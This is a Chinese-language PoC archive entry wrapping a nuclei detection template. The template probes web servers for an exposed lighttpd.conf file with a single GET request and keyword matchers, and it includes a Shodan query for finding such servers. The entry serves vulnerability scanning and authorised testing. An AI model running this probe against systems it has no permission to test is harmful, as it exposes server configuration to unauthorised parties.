---
title: 'lighttpd-config-file: Lighttpd Config File - File Disclosure'
cve: ''
severity: 低危
type: ''
vendor: lighttpd
product: lighttpd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/lighttpd-config-file.yaml
biupoc_url: https://poc.biu.life/ti/RasuIiZsClbA0TSGz0mxO7IBOycCUgmKnVQqsjA0Sbccz68r0zivXKEoPTTIvMJAMh1DSt0auEl4kg5YmdnI0nvBoAY0Bg
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://s4e.io/tools/lighttpd-file-disclosure-detection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.6
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/technologies/lighttpd-detect.yaml
- https://redmine.lighttpd.net/projects/1/wiki/docs_configuration
- https://wiki.archlinux.org/title/Lighttpd
---

# lighttpd-config-file: Lighttpd Config File - File Disclosure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/RasuIiZsClbA0TSGz0mxO7IBOycCUgmKnVQqsjA0Sbccz68r0zivXKEoPTTIvMJAMh1DSt0auEl4kg5YmdnI0nvBoAY0Bg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **影响产品**：lighttpd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Lighttpd Config file is exposed.

## PoC

```yaml
id: lighttpd-config-file

info:
  name: Lighttpd Config File - File Disclosure
  author: DhiyaneshDk
  severity: low
  description: |
    Lighttpd Config file is exposed.
  metadata:
    verified: true
    max-request: 1
    shodan-query: html:"lighttpd.conf"
  tags: exposure,files,lighttpd,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/lighttpd.conf'

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'server.document-root ='
          - 'server.port ='
        condition: and
        case-insensitive: true

      - type: word
        part: content_type
        words:
          - 'application/octet-stream'
# digest: 4b0a00483046022100808a7bdca50454b11308ab849b10387e98f55716ea2b9762fedc750d0cb8dab0022100ba224d9946ab7ff12bf90237af562c5a8631bb0cc9d68172b81a077a4b17282a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_lighttpd-config-file-lighttpd-config-file-file-disclosure.yaml`](../../pocs/2025/2025_lighttpd-config-file-lighttpd-config-file-file-disclosure.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/exposures/files/lighttpd-config-file.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://s4e.io/tools/lighttpd-file-disclosure-detection-scanner
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.6
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/technologies/lighttpd-detect.yaml
- https://redmine.lighttpd.net/projects/1/wiki/docs_configuration
- https://wiki.archlinux.org/title/Lighttpd
